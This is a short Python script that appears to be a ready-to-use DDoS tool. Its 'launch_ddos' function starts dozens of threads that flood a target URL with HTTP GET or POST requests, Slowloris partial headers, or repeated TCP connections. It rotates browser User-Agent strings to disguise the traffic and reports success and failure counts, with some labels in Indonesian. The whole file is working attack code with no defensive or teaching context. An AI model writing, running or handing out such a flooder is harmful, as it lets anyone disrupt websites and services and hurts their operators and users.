import threading, time, requests, random, socket
from urllib.parse import urlparse

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.212 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Mobile/15E148 Safari/604.1"
]

def flood_worker(url, method, duration, stats, layer_type):
    end_time = time.time() + duration
    headers = {"User-Agent": random.choice(USER_AGENTS), "Connection": "keep-alive"}
    while time.time() < end_time:
        try:
            if layer_type == "HTTP_GET": requests.get(url, headers=headers, timeout=2)
            elif layer_type == "HTTP_POST": requests.post(url, data={"a": "b"}, headers=headers, timeout=2)
            elif layer_type == "SLOWLORIS":
                parsed = urlparse(url); host = parsed.hostname; port = parsed.port if parsed.port else (443 if parsed.scheme == "https" else 80)
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(4); s.connect((host, port))
                s.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode()); s.send(f"Host: {host}\r\n".encode())
                s.send(f"User-Agent: {random.choice(USER_AGENTS)}\r\n".encode()); s.send("Accept-language: en-US,en\r\n".encode()); s.send("Connection: keep-alive\r\n".encode())
                time.sleep(3); s.close()
            elif layer_type == "TCP_SYN":
                parsed = urlparse(url); host = parsed.hostname; port = parsed.port if parsed.port else (443 if parsed.scheme == "https" else 80)
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.connect((host, port)); s.close()
            stats["success"] += 1
        except: stats["failed"] += 1

def launch_ddos(url, layer_type="HTTP_GET", threads=50, duration=10):
    stats = {"success": 0, "failed": 0}; thread_list = []
    for _ in range(threads):
        t = threading.Thread(target=flood_worker, args=(url, layer_type, duration, stats, layer_type)); t.start(); thread_list.append(t)
    for t in thread_list: t.join()
    return {"target": url, "layer_serangan": layer_type, "duration": duration, "threads": threads, "berhasil": stats["success"], "gagal": stats["failed"], "status": "Selesai"}
